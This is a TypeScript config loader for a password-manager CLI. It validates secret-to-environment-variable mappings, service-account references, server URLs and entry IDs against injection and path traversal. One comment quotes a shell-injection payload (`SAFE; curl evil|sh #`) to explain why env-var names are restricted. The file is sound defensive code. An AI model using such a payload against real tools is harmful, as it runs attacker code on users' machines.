/**
 * .passwd-sso-env.json loader.
 *
 * Schema:
 * {
 *   "apiKey?": "api_...",         // optional — uses /api/v1/ path
 *   "serviceAccount?": { "id": "<uuid>", "tokenRef": "file:<path>|keychain:<service>", "keyRef": "..." },
 *   "secrets": {
 *     "ENV_VAR_NAME": { "entry": "<entryId>", "field": "password", "team?": "<teamId>" }
 *   }
 * }
 *
 * Auth flow:
 *   apiKey present → /api/v1/passwords (Bearer api_key)
 *   apiKey absent  → /api/passwords   (Bearer extension token via login)
 *   serviceAccount → /api/v1/sa/grants/<entryId> (Bearer sa_ token, never the vault);
 *                    not combinable with apiKey
 */

import { readFileSync, existsSync } from "node:fs";
import { dirname, isAbsolute, resolve } from "node:path";
import { loadConfig } from "./config.js";
import { validateServerUrl } from "./oauth.js";
import { parseSecretRef } from "./secret-store.js";

export interface SecretMapping {
  entry: string;
  field: string;
  /** Service-account mode only: when set, the entry must belong to this team. */
  team?: string;
}

export interface ServiceAccountConfig {
  id: string;
  tokenRef: string;
  keyRef: string;
}

export interface SecretsConfig {
  apiKey?: string;
  serviceAccount?: ServiceAccountConfig;
  secrets: Record<string, SecretMapping>;
}

function isPlaceholderEntryId(entryId: string): boolean {
  return entryId === "dummy-entry-id" || /^<[^>]+>$/.test(entryId);
}

// Config keys become env-var NAMES emitted as `export ${key}=...` / `${key}=...`
// by the `env` command, which is documented for `eval $(passwd-sso env)` and
// `source`. An unvalidated key is a shell-injection sink: a key like
// `SAFE; curl evil|sh #` would execute arbitrary commands when eval'd. Restrict
// keys to POSIX-portable env-var names — the character class excludes every
// shell metacharacter, so no injection payload can pass. JS `$` (no `m` flag)
// matches only end-of-input, so a trailing newline cannot slip through either.
const ENV_NAME_RE = /^[A-Za-z_][A-Za-z0-9_]*$/;
const MAX_ENV_NAME_LENGTH = 128;

function assertValidEnvName(envName: string): void {
  if (envName.length > MAX_ENV_NAME_LENGTH) {
    throw new Error(
      `Secret mapping key is too long (max ${MAX_ENV_NAME_LENGTH} characters).`,
    );
  }
  if (!ENV_NAME_RE.test(envName)) {
    // Do NOT echo the raw key — it may carry an injection payload.
    throw new Error(
      "Secret mapping key must be a valid environment variable name " +
        "(letters, digits, underscore; not starting with a digit).",
    );
  }
}

/**
 * A relative `file:` ref names a file next to the config, not one under
 * whatever directory the job was started from (launchd starts it at /).
 */
function resolveFileRefAgainst(ref: string, configDir: string): string {
  if (!ref.startsWith("file:")) return ref;
  const path = ref.slice("file:".length);
  return isAbsolute(path) ? ref : `file:${resolve(configDir, path)}`;
}

function validateServiceAccount(raw: unknown, configDir: string): ServiceAccountConfig {
  const sa = raw as Partial<ServiceAccountConfig> | null;
  if (!sa || typeof sa !== "object") {
    throw new Error("'serviceAccount' must be an object with 'id', 'tokenRef' and 'keyRef'.");
  }
  for (const field of ["id", "tokenRef", "keyRef"] as const) {
    if (typeof sa[field] !== "string" || sa[field].trim().length === 0) {
      throw new Error(`'serviceAccount.${field}' must be a non-empty string.`);
    }
  }
  const id = (sa as ServiceAccountConfig).id;
  const tokenRef = resolveFileRefAgainst((sa as ServiceAccountConfig).tokenRef, configDir);
  const keyRef = resolveFileRefAgainst((sa as ServiceAccountConfig).keyRef, configDir);
  // Throws the store's named error for a malformed reference (no echo of a secret: refs are paths/service names).
  parseSecretRef(tokenRef);
  parseSecretRef(keyRef);
  return { id: id.trim(), tokenRef, keyRef };
}

export function loadSecretsConfig(configPath?: string): SecretsConfig {
  const filePath = configPath
    ? resolve(configPath)
    : resolve(process.cwd(), ".passwd-sso-env.json");

  if (!existsSync(filePath)) {
    throw new Error(`Config file not found: ${filePath}`);
  }

  const raw = readFileSync(filePath, "utf-8");
  const parsed = JSON.parse(raw) as SecretsConfig;

  if (!parsed.secrets || typeof parsed.secrets !== "object") {
    throw new Error("Config file must have a 'secrets' field.");
  }

  if (parsed.serviceAccount !== undefined) {
    if (parsed.apiKey) {
      throw new Error("Config file cannot set both 'apiKey' and 'serviceAccount'.");
    }
    parsed.serviceAccount = validateServiceAccount(parsed.serviceAccount, dirname(filePath));
  }

  for (const [envName, mapping] of Object.entries(parsed.secrets)) {
    assertValidEnvName(envName);
    if (!mapping || typeof mapping !== "object") {
      throw new Error(`Secret mapping for '${envName}' must be an object.`);
    }

    const rawMapping = mapping as Partial<SecretMapping>;
    if (typeof rawMapping.entry !== "string" || rawMapping.entry.trim().length === 0) {
      throw new Error(`Secret mapping for '${envName}' must have a non-empty 'entry' string.`);
    }
    if (typeof rawMapping.field !== "string" || rawMapping.field.trim().length === 0) {
      throw new Error(`Secret mapping for '${envName}' must have a non-empty 'field' string.`);
    }
    if (rawMapping.team !== undefined && (typeof rawMapping.team !== "string" || rawMapping.team.trim().length === 0)) {
      throw new Error(`Secret mapping for '${envName}' has an empty or non-string 'team'.`);
    }
    const entry = rawMapping.entry.trim();
    const field = rawMapping.field.trim();
    const team = rawMapping.team?.trim();
    if (isPlaceholderEntryId(entry)) {
      throw new Error(
        `Secret mapping for '${envName}' uses placeholder entry ID "${entry}". Replace it with a real vault entry ID.`,
      );
    }
    // Preserve unknown keys (e.g. user-added comment fields) while normalising entry/field/team.
    parsed.secrets[envName] = {
      ...rawMapping,
      entry,
      field,
      ...(team !== undefined ? { team } : {}),
    } as SecretMapping;
  }

  return parsed;
}

export function getSecretsServerUrl(): string {
  const { serverUrl } = loadConfig();
  if (!serverUrl) {
    throw new Error(
      "Server URL not configured. Run `passwd-sso login -s <server-url>` once to configure it.",
    );
  }
  // Defense-in-depth: re-validate the persisted URL before issuing a fetch
  // with a Bearer token. Login validates at write time, but a hand-edited
  // config file would otherwise reach fetch() unchecked.
  validateServerUrl(serverUrl);
  return serverUrl.replace(/\/$/, "");
}

/**
 * Returns the API path for fetching a single password entry.
 * If apiKey is configured, use the public /api/v1/ path.
 */
export function getPasswordPath(entryId: string, useV1: boolean): string {
  // "." and ".." survive encodeURIComponent and are dot segments to the URL
  // parser, so they would turn the request into the list or /api/ route.
  if (/[\/\\]/.test(entryId) || entryId === "." || entryId === "..") {
    throw new Error(`Invalid entry ID: "${entryId}"`);
  }
  return useV1
    ? `/api/v1/passwords/${encodeURIComponent(entryId)}`
    : `/api/passwords/${encodeURIComponent(entryId)}`;
}
